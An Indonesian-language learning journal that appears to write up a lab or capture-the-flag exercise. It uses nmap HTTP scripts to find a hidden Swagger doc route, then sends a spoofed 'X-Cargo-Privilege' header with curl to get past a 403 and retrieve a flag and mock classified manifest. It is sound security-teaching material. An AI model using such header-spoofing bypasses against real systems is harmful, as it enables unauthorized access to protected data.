\# Jurnal Belajar Web Pentest: Nmap Service Enumeration \& Header Spoofing



\* \*\*Tanggal:\*\* 2 Desember 2026

\* \*\*Nama Lab:\*\* AeroLogix Cargo Tracker

\* \*\*Metode:\*\* Network Scanning (Nmap Scripts) + HTTP Header Manipulation (`curl`)

\* \*\*Flag Ditemukan:\*\* `KILAS{nm4p\_s3rv1c3\_3num\_m4n1f3st\_6b82f0}`

\* \*\*Topik Utama:\*\* Service \& Header Enumeration, Hidden API Documentation (Swagger/OpenAPI), Custom Authorization Header Spoofing.



\---



\## 1. Ringkasan Alur Investigasi



1\. \*\*Information Gathering via Nmap:\*\* Melakukan \*scan\* mendalam menggunakan skrip Nmap HTTP untuk mendeteksi \*header\* tersembunyi dan rute dokumentasi API.

2\. \*\*Endpoint Discovery:\*\* Menemukan petunjuk rute dokumentasi dari \*response header\* (`X-Operational-Docs: /api-docs`).

3\. \*\*API Documentation Analysis:\*\* Membaca struktur file Swagger JSON (`/api-docs`) untuk mengetahui nama \*endpoint\* rahasia serta syarat \*header\* otorisasi yang dibutuhkan (`X-Cargo-Privilege`).

4\. \*\*Authorization Bypass / Header Spoofing:\*\* Mengirimkan \*custom HTTP header\* yang sesuai menggunakan `curl` untuk mengecoh server agar memberikan akses ke data manifest kargo rahasia.



\---



\## 2. Catatan Langkah Demi Langkah



\### Langkah 1: Memindai Port \& Header dengan Nmap Script



Perintah Nmap yang dijalankan:



```bash

nmap -p 8005 -sV --script http-enum,http-headers,http-methods 192.168.0.100



```



\* \*\*Ulasan Teknis:\*\*

\* `--script http-headers`: Berfungsi menarik seluruh \*response header\* dari server HTTP. Dari sini, kita mendapati baris menarik:

```http

Server: AeroLogix-Dispatch/4.2.0

X-Operational-Docs: /api-docs

X-Service-Mesh: internal-ops-cluster-alpha



```





\* Header `X-Operational-Docs: /api-docs` memberikan petunjuk langsung di mana dokumentasi API tersembunyi berada tanpa harus menebak-nebak lewat \*wordlist\*.







\### Langkah 2: Membaca Dokumentasi API (Swagger JSON)



Dengan mengakses `\[http://192.168.0.100:8005/api-docs](http://192.168.0.100:8005/api-docs)`, server mengembalikan struktur JSON Swagger yang menjelaskan rute serta parameter yang diterima:



\* \*\*Path ditemukan:\*\* `/ops/cargo-manifest` (Method: `GET`)

\* \*\*Parameter yang diminta:\*\* Header bernama `X-Cargo-Privilege` dengan nilai yang sah: `'operational-superadmin'`.



\### Langkah 3: Mengirim Permintaan dengan `curl` \& Custom Header



Saat rute `/ops/cargo-manifest` diakses langsung tanpa header khusus, server menolak dengan kode `403 Forbidden`. Untuk mengatasinya, kita menyisipkan \*header\* sesuai spesifikasi Swagger menggunakan opsi `-H` pada `curl`:



```bash

curl -H "X-Cargo-Privilege: operational-superadmin" http://192.168.0.100:8005/ops/cargo-manifest



```



\*\*Hasil Respons Berhasil (200 OK):\*\*



```json

{

&#x20; "authorization\_flag": "KILAS{nm4p\_s3rv1c3\_3num\_m4n1f3st\_6b82f0}",

&#x20; "cargo\_type": "Classified Defense Avionics \& Telemetry Hardware",

&#x20; "destination": "Halim Perdanakusuma AFB",

&#x20; "manifest\_id": "CARGO-SEC-MIL-9011",

&#x20; "status": "authorized",

&#x20; "verified\_by": "AeroLogix Senior Operations Controller"

}



```



\---



\## 3. Catatan \& Tips untuk Menghadapi Kasus Serupa di Masa Depan



Jika kamu menemukan tantangan atau kasus uji keamanan dengan pola serupa, ingat poin-poin berikut:



1\. \*\*Selalu Analisis Response Headers:\*\* Jangan hanya melihat halaman web yang tampil di browser. Gunakan Nmap, Burp Suite, atau `curl -i` untuk memeriksa seluruh \*header\* HTTP. Developer sering kali meninggalkan informasi debugging, rute dokumentasi, atau versi server di sana.

2\. \*\*Cari File Dokumentasi API:\*\* Istilah seperti `/api-docs`, `/swagger/`, `/swagger.json`, `/openapi.json`, atau `/docs` adalah harta karun bagi penguji karena memetakan seluruh fungsi tersembunyi yang dibuat oleh pengembang backend.

3\. \*\*Pahami Cara Kerja Header Spoofing:\*\* Jika suatu \*endpoint\* mengembalikan pesan error seperti \*"Diperlukan header X-..."\*, pastikan kamu tahu cara menyisipkannya di baris perintah:

\* \*\*Menggunakan `curl`:\*\* `-H "Nama-Header: Nilai-Header"`

\* \*\*Menggunakan Python (Requests):\*\* `headers = {'Nama-Header': 'Nilai-Header'}` lalu `requests.get(url, headers=headers)`

